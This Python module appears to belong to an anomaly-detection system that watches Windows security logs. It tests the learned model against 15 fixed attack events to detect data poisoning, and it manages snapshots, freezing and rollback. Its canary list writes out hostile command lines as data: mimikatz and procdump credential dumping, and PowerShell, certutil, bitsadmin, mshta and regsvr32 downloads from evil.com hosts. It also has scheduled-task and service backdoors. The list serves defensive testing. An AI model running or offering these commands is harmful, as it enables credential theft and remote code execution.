"""
primary/model_health.py
-----------------------
looks after the live model: keeps it on disk together with a few older copies, and tests it.

a model that learns can be taught. whoever decides what it sees can feed it attacks a little at a
time, until they look normal. so after every training it has to recognize 15 known attacks. they are
only ever scored, never learned: teaching the model its own test would make it blind to exactly these.

one bad result means little. where strangers guess passwords all day, the model has blind spells and
comes out of them by itself. one that is being taught attacks does not. so the last 20 results count
together. ARCHITECTURE.md has the numbers. what is done about it is up to secondary/poison_detector.py.
"""

from __future__ import annotations

import os
import re
from collections.abc import Callable
from datetime import datetime, timedelta, timezone
from pathlib import Path

import numpy as np

from storage import mention_pickles, read_json, write_json

from .realtime_scorer import RealtimeScorer

HEALTHY = 0.50          # average score of the known attacks after one training
BLIND = 0.40            # and after the last 20. on untouched logs it was never under 0.44
KEEP_TESTS = 20
GROWN = 1_000           # events, before that the result swings from 0.4 to 0.8 whatever it is fed
SNAPSHOT_EVERY = timedelta(days=7)
KEEP_SNAPSHOTS = 4
SNAPSHOT = re.compile(r"snapshot_\d{8}_\d{6}\.json")
KEEP_DAYS = 60

CANARY_EVENTS: list[dict] = [
    # mimikatz / credential dump
    {"event_id": 4688, "timestamp": "2024-01-01T02:00:00Z",
     "SubjectUserName": "svc_account", "computer": "DC01",
     "NewProcessName": "C:\\\\Windows\\\\Temp\\\\mimi.exe",
     "CommandLine": "mimikatz.exe sekurlsa::logonpasswords",
     "ParentProcessName": "C:\\\\Windows\\\\System32\\\\cmd.exe"},

    # powershell encoded + download
    {"event_id": 4688, "timestamp": "2024-01-01T02:01:00Z",
     "SubjectUserName": "user1", "computer": "WS01",
     "NewProcessName": "C:\\\\Windows\\\\System32\\\\WindowsPowerShell\\\\v1.0\\\\powershell.exe",
     "CommandLine": "powershell.exe -nop -noexit -enc SQBFAFgAIAAoAE4AZQB3AC0ATwBiAGoAZQBjAHQAIABOAGUAdAAuAFcAZQBiAEMAbABpAGUAbgB0ACkALgBEAG8AdwBuAGwAbwBhAGQAUwB0AHIAaQBuAGcAKAAnAGgAdAB0AHAAOgAvAC8AZQB2AGkAbAAuAGMAbwBtAC8AcABhAHkAbABvAGEAZAAnACkA",
     "ParentProcessName": "C:\\\\Windows\\\\System32\\\\cmd.exe"},

    # audit log cleared
    {"event_id": 1102, "timestamp": "2024-01-01T03:00:00Z",
     "SubjectUserName": "admin", "computer": "SERVER01"},

    # service binary path modification
    {"event_id": 4688, "timestamp": "2024-01-01T02:30:00Z",
     "SubjectUserName": "attacker", "computer": "WS02",
     "NewProcessName": "C:\\\\Windows\\\\System32\\\\sc.exe",
     "CommandLine": "sc config Spooler binPath= \"C:\\\\Windows\\\\Temp\\\\backdoor.exe\"",
     "ParentProcessName": "C:\\\\Windows\\\\System32\\\\cmd.exe"},

    # lsass access
    {"event_id": 10, "timestamp": "2024-01-01T02:05:00Z",
     "SubjectUserName": "svc_account", "computer": "DC01",
     "NewProcessName": "C:\\\\Windows\\\\Temp\\\\procdump.exe",
     "CommandLine": "procdump.exe -ma lsass.exe lsass.dmp",
     "ParentProcessName": "C:\\\\Windows\\\\System32\\\\cmd.exe"},

    # certutil download
    {"event_id": 4688, "timestamp": "2024-01-01T02:10:00Z",
     "SubjectUserName": "user2", "computer": "WS03",
     "NewProcessName": "C:\\\\Windows\\\\System32\\\\certutil.exe",
     "CommandLine": "certutil -urlcache -f http://192.168.1.100/payload.exe payload.exe",
     "ParentProcessName": "C:\\\\Windows\\\\System32\\\\cmd.exe"},

    # mshta execution
    {"event_id": 4688, "timestamp": "2024-01-01T02:15:00Z",
     "SubjectUserName": "user3", "computer": "WS04",
     "NewProcessName": "C:\\\\Windows\\\\System32\\\\mshta.exe",
     "CommandLine": "mshta.exe http://evil.com/payload.hta",
     "ParentProcessName": "C:\\\\Windows\\\\System32\\\\cmd.exe"},

    # office spawning powershell (macro attack)
    {"event_id": 4688, "timestamp": "2024-01-01T09:05:00Z",
     "SubjectUserName": "user4", "computer": "WS05",
     "NewProcessName": "C:\\\\Windows\\\\System32\\\\WindowsPowerShell\\\\v1.0\\\\powershell.exe",
     "CommandLine": "powershell.exe -w hidden -c IEX(New-Object Net.WebClient).DownloadString('http://c2.evil.com/agent')",
     "ParentProcessName": "C:\\\\Program Files\\\\Microsoft Office\\\\root\\\\Office16\\\\WINWORD.EXE"},

    # net user enumeration
    {"event_id": 4688, "timestamp": "2024-01-01T02:20:00Z",
     "SubjectUserName": "attacker", "computer": "WS06",
     "NewProcessName": "C:\\\\Windows\\\\System32\\\\net.exe",
     "CommandLine": "net user /domain",
     "ParentProcessName": "C:\\\\Windows\\\\System32\\\\cmd.exe"},

    # wmic remote execution
    {"event_id": 4688, "timestamp": "2024-01-01T02:25:00Z",
     "SubjectUserName": "lateral_user", "computer": "WS07",
     "NewProcessName": "C:\\\\Windows\\\\System32\\\\wbem\\\\WMIC.exe",
     "CommandLine": "wmic /node:192.168.1.50 process call create \"cmd.exe /c whoami\"",
     "ParentProcessName": "C:\\\\Windows\\\\System32\\\\cmd.exe"},

    # explicit credential use (pass-the-hash indicator)
    {"event_id": 4648, "timestamp": "2024-01-01T02:40:00Z",
     "SubjectUserName": "compromised_user", "computer": "DC01",
     "TargetUserName": "Administrator", "TargetDomainName": "CORP"},

    # failed login burst (brute force)
    {"event_id": 4625, "timestamp": "2024-01-01T02:45:00Z",
     "SubjectUserName": "brute_user", "computer": "WS08",
     "TargetUserName": "Administrator"},

    # scheduled task creation
    {"event_id": 4688, "timestamp": "2024-01-01T02:50:00Z",
     "SubjectUserName": "attacker", "computer": "WS09",
     "NewProcessName": "C:\\\\Windows\\\\System32\\\\schtasks.exe",
     "CommandLine": "schtasks /create /sc ONLOGON /tn Backdoor /tr C:\\\\Windows\\\\Temp\\\\backdoor.exe",
     "ParentProcessName": "C:\\\\Windows\\\\System32\\\\cmd.exe"},

    # bitsadmin transfer
    {"event_id": 4688, "timestamp": "2024-01-01T02:55:00Z",
     "SubjectUserName": "attacker", "computer": "WS10",
     "NewProcessName": "C:\\\\Windows\\\\System32\\\\bitsadmin.exe",
     "CommandLine": "bitsadmin /transfer job /download /priority high http://evil.com/payload C:\\\\payload.exe",
     "ParentProcessName": "C:\\\\Windows\\\\System32\\\\cmd.exe"},

    # regsvr32 squiblydoo
    {"event_id": 4688, "timestamp": "2024-01-01T03:05:00Z",
     "SubjectUserName": "user5", "computer": "WS11",
     "NewProcessName": "C:\\\\Windows\\\\System32\\\\regsvr32.exe",
     "CommandLine": "regsvr32.exe /s /n /u /i:http://evil.com/payload.sct scrobj.dll",
     "ParentProcessName": "C:\\\\Windows\\\\System32\\\\cmd.exe"},
]


class ModelHealth:
    def __init__(self, scorer: RealtimeScorer, folder: str | Path = "./primary_health"):
        self.folder = Path(folder)
        self.folder.mkdir(parents=True, exist_ok=True)
        self._live = self.folder / "live_model.json"
        self.when_blind: Callable[[], object] = lambda: None
        self._use(scorer)
        self._load()

    def _use(self, scorer: RealtimeScorer) -> None:
        """the history starts again with another model: it says nothing about this one."""
        self.scorer = scorer
        scorer.after_training = self._after_training
        self.tests: list[float] = []            # average score of the known attacks after each of the last trainings
        self.canary_days: list[dict] = []       # the same per day, oldest first
        self.score_days: list[dict] = []        # and how the events of the day were scored

    def _load(self) -> None:
        try:
            saved = read_json(self._live)
            if saved is None:
                mention_pickles(self.folder)
                return
            self._use(RealtimeScorer.from_state(saved["model"]))
            self.tests = saved.get("tests", [])
            self.canary_days, self.score_days = saved["canary_days"], saved["score_days"]
        except (ValueError, KeyError, TypeError, AttributeError) as problem:
            aside = self._live.with_suffix(".unusable")
            os.replace(self._live, aside)
            print(f"the saved model cannot be used, it is now called {aside}. the model learns again. "
                  f"what is wrong with it: {problem!r}")

    def save(self) -> None:
        write_json(self._live, {
            "model": self.scorer.state(), "tests": self.tests,
            "canary_days": self.canary_days, "score_days": self.score_days,
        })

    # ------------------------------------------------------------------
    # testing
    # ------------------------------------------------------------------

    @property
    def grown(self) -> bool:
        """whether there is a result to go by. those of its first steps are not kept."""
        return bool(self.tests)

    @property
    def blind(self) -> bool:
        return len(self.tests) == KEEP_TESTS and float(np.mean(self.tests)) < BLIND

    def known_attacks(self) -> float:
        """how it scores them right now, on average."""
        results = self.scorer.score_many(CANARY_EVENTS, [False] * len(CANARY_EVENTS))
        return float(np.mean([r["anomaly_score"] for r in results]))

    def _test(self) -> None:
        average = self.known_attacks()
        if self.scorer.events_learned < GROWN:
            status = "HEALTHY" if average >= HEALTHY else "LEARNING"
            self.canary_days = [{"date": _today(), "status": status, "mean_canary_score": round(average, 4), "tests": 0}]
            return
        self.tests = [*self.tests, round(average, 4)][-KEEP_TESTS:]
        days = [d for d in self.canary_days if d["tests"]]
        today = days.pop() if days and days[-1]["date"] == _today() else {"mean_canary_score": 0.0, "tests": 0}
        count = today["tests"] + 1
        mean = today["mean_canary_score"] + (average - today["mean_canary_score"]) / count
        status = "CRITICAL" if self.blind else "HEALTHY" if mean >= HEALTHY else "WARNING"
        self.canary_days = days[1 - KEEP_DAYS:] + [
            {"date": _today(), "status": status, "mean_canary_score": round(mean, 4), "tests": count}
        ]

    def _after_training(self) -> None:
        self._test()
        if self.blind:
            self.when_blind()
        elif self.grown and self.tests[-1] >= HEALTHY:
            newest = self.snapshots()[-1:]
            if not newest or _taken_at(newest[0]) < datetime.now(timezone.utc) - SNAPSHOT_EVERY:
                self.take_snapshot()

    def record_scores(self, scores: list[float], date: str | None = None) -> None:
        """adds to the picture of the day: how many events scored under 0.1, under 0.2 and so on."""
        if not scores or not self.grown:
            return
        date = date or _today()
        counts = np.histogram(scores, bins=10, range=(0, 1))[0].tolist()
        if self.score_days and self.score_days[-1]["date"] == date:
            counts = [a + b for a, b in zip(self.score_days.pop()["hist"], counts)]
        self.score_days = self.score_days[1 - KEEP_DAYS:] + [{"date": date, "hist": counts}]

    # ------------------------------------------------------------------
    # stopping and going back
    # ------------------------------------------------------------------

    @property
    def is_frozen(self) -> bool:
        return bool(self.scorer.frozen_because)

    def freeze(self, reason: str) -> None:
        """events are still judged, but not learned. part of what is saved, so a restart does not lift it."""
        self.scorer.frozen_because = reason
        print(f"the model stops learning: {reason}")

    def unfreeze(self) -> None:
        self.scorer.frozen_because = ""
        print("the model learns again")

    def snapshots(self) -> list[Path]:
        """copies of the model from when it was healthy, oldest first."""
        return sorted(p for p in self.folder.glob("snapshot_*.json") if SNAPSHOT.fullmatch(p.name))

    def take_snapshot(self) -> None:
        self.scorer.save(self.folder / f"snapshot_{datetime.now(timezone.utc):%Y%m%d_%H%M%S}.json")
        for old in self.snapshots()[:-KEEP_SNAPSHOTS]:
            old.unlink()

    def rollback(self) -> str | None:
        """
        puts an older copy in the place of the model and returns its name. not the newest one when
        there are more: the trouble may have started before it was taken.
        """
        for path in reversed(self.snapshots()[:-1] or self.snapshots()):
            try:
                older = RealtimeScorer.load(path)
            except ValueError as problem:
                print(f"{path} cannot be used: {problem}")
                continue
            # whoever fed the model bad events may still be at it
            older.frozen_because = self.scorer.frozen_because
            self._use(older)
            self._test()
            print(f"the model is back to {path.name}")
            return path.name
        return None

    def status(self) -> dict:
        latest = self.canary_days[-1] if self.canary_days and self.scorer.ready else {}
        snapshots = self.snapshots()
        return {
            "frozen": self.is_frozen,
            "freeze_reason": self.scorer.frozen_because,
            "snapshots": len(snapshots),
            "latest_snapshot": _taken_at(snapshots[-1]).isoformat() if snapshots else None,
            "canary_days": len(self.canary_days),
            "latest_canary": latest.get("mean_canary_score"),
            "latest_status": latest.get("status", "LEARNING"),
            "ready": self.scorer.ready,
            "buffer_size": self.scorer.remembered,
            "events_processed": self.scorer.events_learned,
        }


def _today() -> str:
    return datetime.now(timezone.utc).date().isoformat()


def _taken_at(snapshot: Path) -> datetime:
    return datetime.strptime(snapshot.stem, "snapshot_%Y%m%d_%H%M%S").replace(tzinfo=timezone.utc)
